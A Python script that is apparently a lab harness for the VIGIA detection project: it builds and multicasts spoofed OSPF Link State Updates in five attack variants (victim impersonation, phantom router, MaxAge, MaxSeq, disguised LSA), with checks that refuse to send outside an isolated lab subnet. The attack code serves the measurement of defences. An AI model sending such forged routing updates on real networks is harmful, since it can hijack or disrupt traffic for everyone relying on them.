#!/usr/bin/env python3
# SPDX-License-Identifier: Apache-2.0
"""Lab-only OSPF LSA injector for reproducing the detection matrix.

SAFETY RAILS — this refuses to transmit unless BOTH hold:
  1. the environment variable VIGIA_LAB_CONFIRM=1 is set, and
  2. the chosen interface's IPv4 address is inside the lab access subnet
     10.1.50.0/24.
These make it hard to point at anything but the isolated VIGIA lab.

It reproduces published IGP attacks (Nakibly et al., NDSS 2012) against the
deliberately-misconfigured access segment, so VIGIA's detection can be
measured. Do not run it on any network you are not explicitly authorised to
test. Depending on the scenario, a real injection also needs an established
OSPF adjacency; this tool sends a crafted Link State Update and is intended as
a reproduction harness, not a turnkey exploit.
"""

from __future__ import annotations

import argparse
import ipaddress
import os
import sys

from lsa_forge import (
    INITIAL_SEQ,
    MAX_AGE,
    MAX_SEQ,
    build_lsa,
    build_ospf_lsu,
    disguise,
)

LAB_SUBNET = ipaddress.ip_network("10.1.50.0/24")
ALL_SPF_ROUTERS = "224.0.0.5"


def _refuse_unless_lab(iface: str) -> None:
    if os.environ.get("VIGIA_LAB_CONFIRM") != "1":
        sys.exit("refusing: set VIGIA_LAB_CONFIRM=1 to confirm this is the lab")
    try:
        from scapy.all import get_if_addr  # type: ignore
    except ImportError:
        sys.exit("scapy is required to send; install it in the attacker node")
    addr = get_if_addr(iface)
    try:
        in_lab = ipaddress.ip_address(addr) in LAB_SUBNET
    except ValueError:
        in_lab = False
    if not in_lab:
        sys.exit(
            f"refusing: {iface} address {addr} is not in the lab subnet "
            f"{LAB_SUBNET}; this tool only runs in the isolated lab"
        )


def _ip_u32(dotted: str) -> int:
    return int(ipaddress.ip_address(dotted))


def _send(iface: str, router_id: str, area: str, lsa: bytes) -> None:
    from scapy.all import IP, Ether, sendp  # type: ignore

    lsu = build_ospf_lsu(_ip_u32(router_id), _ip_u32(area), [lsa])
    pkt = (
        Ether(dst="01:00:5e:00:00:05")
        / IP(dst=ALL_SPF_ROUTERS, proto=89, ttl=1)
        / bytes(lsu)
    )
    sendp(pkt, iface=iface, verbose=True)


def main() -> int:
    p = argparse.ArgumentParser(description="VIGIA lab OSPF injector (lab only)")
    p.add_argument("-i", "--iface", default="eth1")
    p.add_argument("--router-id", default="10.1.50.66")
    p.add_argument("--area", default="0.0.0.1")
    p.add_argument(
        "attack",
        choices=["unattested", "new-router", "maxage", "maxseq", "disguised"],
    )
    args = p.parse_args()
    _refuse_unless_lab(args.iface)

    victim = _ip_u32("10.255.0.5")  # pretend to be / target r5
    if args.attack == "unattested":
        lsa = build_lsa(1, victim, victim, INITIAL_SEQ)
    elif args.attack == "new-router":
        phantom = _ip_u32("10.66.66.66")
        lsa = build_lsa(1, phantom, phantom, INITIAL_SEQ)
    elif args.attack == "maxage":
        lsa = build_lsa(1, victim, victim, INITIAL_SEQ, age=MAX_AGE)
    elif args.attack == "maxseq":
        lsa = build_lsa(1, victim, victim, MAX_SEQ)
    else:  # disguised
        real = build_lsa(1, victim, victim, 0x08000005, body=b"\x01\x02\x03\x04")
        lsa = disguise(real, new_body=b"\x09\x09\x09\x09")

    _send(args.iface, args.router_id, args.area, lsa)
    print(f"sent '{args.attack}' LSA on {args.iface}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
